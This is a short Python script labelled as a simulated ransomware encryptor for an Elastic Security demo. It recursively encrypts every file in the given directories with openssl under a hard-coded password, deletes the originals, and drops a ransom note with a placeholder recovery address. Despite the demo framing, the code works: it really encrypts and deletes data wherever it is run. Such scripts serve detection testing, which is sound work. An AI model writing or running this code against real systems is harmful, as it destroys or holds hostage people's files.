# Simulated ransomware encryptor (demo). Uses openssl to encrypt files in given dirs and drops notes.
import os, subprocess, sys
NOTE = """!!! YOUR FILES HAVE BEEN ENCRYPTED !!!
All your databases and backups are encrypted with AES-256.
To restore them contact: recover-zerolock@onionmail.example  ID: AZ-7731-DEMO
(This is a simulated ransomware note generated for an Elastic Security demo.)
"""
for root in sys.argv[1:]:
    for dp, _, files in os.walk(root):
        for f in files:
            p = os.path.join(dp, f)
            if p.endswith(".zlck") or f.startswith("README_RESTORE"): continue
            subprocess.run(["openssl", "enc", "-aes-256-cbc", "-salt", "-pbkdf2", "-in", p, "-out", p + ".zlck", "-pass", "pass:demo-not-real-7731"], check=False)
            os.remove(p)
        open(os.path.join(dp, "README_RESTORE_FILES.txt"), "w").write(NOTE)
